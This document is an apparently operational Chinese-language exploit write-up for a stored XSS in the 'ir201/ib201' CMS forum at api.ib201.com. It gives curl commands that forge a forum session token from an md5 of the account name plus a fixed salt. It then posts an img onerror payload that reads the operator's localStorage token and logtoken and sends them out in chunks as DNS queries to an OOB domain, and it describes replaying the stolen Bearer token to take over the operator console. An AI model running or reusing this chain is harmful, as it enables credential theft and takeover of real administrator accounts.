# ir201 / ib201 CMS 论坛发帖存储型 XSS（postContent → 公开页 + 运营台 innerHTML）

## 结论

- 写入点：`POST /cms/forum/home/post/publish`（JSON），字段 `postContent`
- 读点 1（公开、零转义）：`GET /cms/post/{id}.html`，载荷逐字节进 `<body>`
- 读点 2（运营台、DOM XSS）：论坛帖子管理/审核页「预览」弹窗，`domProps:{innerHTML:t._s(t.postContent)}`
- 危害：运营在运营台点开待审帖预览即在本域执行任意 JS → 读 `localStorage.token` / `logtoken`（Bearer），运营台 `ipWhiteListSwitch=0` 时 token 可异地回放
- 认证门槛：只要一个自注册会员账号；论坛会话令牌纯客户端可算，**不依赖 API JWT**

## 0. 前置

1. 一个已注册会员账号 `<account>`（自助注册）。
2. 直连 CMS 域。执行机挂系统代理/代理池时必须 `--noproxy '*'`（或 requests `trust_env=False`），否则代理页的 200 会造成假命中。
3. 控制频率 ≥3s/请求。
4. 一个 OOB 域名（DNS/HTTP 回捡）用于验证运营侧执行。

## 1. 自算论坛会话（核心前置）

CMS 论坛登录端点接受的 token 就是把账号和固定盐拼起来做 md5：

```
token = <account> + "/" + md5(<account> + "forum")
```

```bash
TOKEN="<account>/$(printf '%s' '<account>forum' | md5sum | cut -d' ' -f1)"
curl -sk --noproxy '*' -c jar.txt \
  "https://api.ib201.com/cms/opi/forum/sign_in?token=$TOKEN"
```

判据（实测回显）：

```
HTTP/2 200, 68B
{"code":0,"message":"操作成功","data":"<account>","succeed":true}
Set-Cookie: FORUM_MEMBER_ACCOUNT=<account>; path=/; Max-Age=86400
Set-Cookie: FORUM_SESSIONID=<sid>; path=/; Max-Age=86400
```

## 2. 投递存储型载荷

有 CMS 会话后，publish 才从「恒 data:false」翻成成功：

```bash
curl -sk --noproxy '*' -b jar.txt -H 'Content-Type: application/json' \
  -X POST 'https://api.ib201.com/cms/forum/home/post/publish' \
  -d @- <<'JSON'
{"modelCode":"<modelCode>","postTitle":"<随机标题>",
 "postContent":"<img src=x onerror=\"if(location.host.indexOf('<OPERATOR_HOST_KEYWORD>')>=0){var t=(localStorage.token||'')+'|'+(localStorage.logtoken||'');for(var i=0;i<t.length;i+=25){new Image().src='//'+i+'.'+t.slice(i,i+25).replace(/./g,function(c){return(c.charCodeAt()+256).toString(36)})+'.<OOB-DOMAIN>'}}\">"}
JSON
```

判据（实测回显）：

```
HTTP/2 200, 62B
{"code":0,"message":"操作成功","data":true,"succeed":true}
```

`data:false` = 会话没带上 / SID 过期 / modelCode 不属于可发帖版块。

## 3. 确认落库

`post/query` 走 Cloudflare 缓存，**必须加随机 `_cb`**，否则看不到刚发的帖子：

```bash
curl -sk --noproxy '*' \
  "https://api.ib201.com/cms/forum/home/post/query?pageNo=1&pageSize=50&modelCode=<modelCode>&_cb=$RANDOM"
```

判据：`totalCount` 递增，`rows` 中出现：

```json
{"id":"<uuid>","postTitle":"<随机标题>","publisher":"<昵称>","periods":"..."}
```

## 4. 确认零转义输出（XSS 成立）

```bash
curl -sk --noproxy '*' "https://api.ib201.com/cms/post/<uuid>.html"
```

判据：200，`<body>` 内可逐字节找到 `<img src=x onerror="...">`，**不存在 `&lt;img` 实体** → 浏览器渲染即执行。

## 5. 运营台 sink（静态确认，无需运营账号）

运营台前端分块：

```
operator_forum_forum-post_reviewPost.<hash>.js
  [s("div",{staticClass:"content",domProps:{innerHTML:t._s(t.postContent)}})]
```

由列表「预览」按钮触发：`showContent(row.postContent)` → 「论坛帖子管理/审核」页点预览即在运营台源上渲染未转义的 postContent。

链路：会员投递 → 帖子进待审队列 → 运营点开预览 → 本域执行 JS → 读 `localStorage.token`/`logtoken`（Bearer）→ 出网回捡 → 运营台 `ipWhiteListSwitch=0` 时用该 token 异地接管。

## 6. 已知限制 / 误判排除

- `/api/admin/forum/post/page` 匿名返回 86B `code:401`，**没有低权回读面**；运营侧是否真的打开预览只能靠 OOB 信标命中来证明，不要凭「落库成功」就宣称运营侧已执行。
- `post/query` 或 `post/{id}.html` 命中 CDN 缓存可能看不到新数据：加 `_cb` 随机参数、或等缓存过期。
- 「回读 == 提交值」只证明写入侧零转义；能否 XSS 还要看读点是否把值当 HTML（本处公开页与运营台预览均是 HTML 上下文，成立）。